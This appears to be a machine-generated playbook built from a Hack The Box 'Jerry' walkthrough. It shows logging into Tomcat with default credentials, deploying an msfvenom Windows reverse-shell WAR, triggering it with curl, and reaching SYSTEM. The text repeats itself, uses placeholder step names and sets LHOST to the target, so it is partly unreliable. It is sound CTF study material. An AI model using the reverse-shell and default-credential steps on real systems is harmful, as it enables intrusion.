# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-53244E33C98D3321`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Jerry/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Jerry/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon I think it would be a path to check that. But unluckily, it would not our target. By checking the error page, we can get the default credit By using the default credit tomcat:s3cret We can get the version of system Windows Server 2012 R2, so I think we can use some kernel vulners here, but it would not be our first choice. In this page, I want to go to the /host-manager page, but the default user access denied. But in the bottom of this page, we can deploy a war file here. I’ll use msfvenon to create a windows reverse shell that can be caught with nc: msfvenom -p windows/x64/shell_reverse_tcp LHOST={target_ip} LPORT=443 -f war > rev_shell.war Then we just open nc and handle it. curl http://{target_ip}:8080/rev_shell/qskeomvjakwawpb.jsp We found it was SYSYEM user.

## Concept

1,Recon I think it would be a path to check that. But unluckily, it would not our target. By checking the error page, we can get the default credit By using the default credit tomcat:s3cret We can get the version of system Windows Server 2012 R2, so I think we can use some kernel vulners here, but it would not be our first choice. In this page, I want to go to the /host-manager page, but the default user access denied. But in the bottom of this page, we can deploy a war file here. I’ll use msfvenon to create a windows reverse shell that can be caught with nc: msfvenom -p windows/x64/shell_reverse_tcp LHOST={target_ip} LPORT=443 -f war > rev_shell.war Then we just open nc and handle it. curl http://{target_ip}:8080/rev_shell/qskeomvjakwawpb.jsp We found it was SYSYEM user.

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, netcat, file, radare2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT     STATE SERVICE VERSION
8080/tcp open  http    Apache Tomcat/Coyote JSP engine 1.1
|_http-open-proxy: Proxy might be redirecting requests
|_http-favicon: Apache Tomcat
|_http-title: Apache Tomcat/7.0.88
|_http-server-header: Apache-Coyote/1.1

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
searchsploit Apache Tomcat 7.0.88
---------------------------------------------------- ---------------------------------
 Exploit Title                                      |  Path
---------------------------------------------------- ---------------------------------
Apache Tomcat < 9.0.1 (Beta) / < 8.5.23 / < 8.0.47  | jsp/webapps/42966.py
Apache Tomcat < 9.0.1 (Beta) / < 8.5.23 / < 8.0.47  | windows/webapps/42953.txt
---------------------------------------------------- ---------------------------------
Shellcodes: No Results

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
jar -ft rev_shell.war     
Picked up _JAVA_OPTIONS: -Dawt.useSystemAAFontSettings=on -Dswing.aatext=true
META-INF/
META-INF/MANIFEST.MF
WEB-INF/
WEB-INF/web.xml
qskeomvjakwawpb.jsp

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** whoami
nt authority\system

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Jerry/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Jerry/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
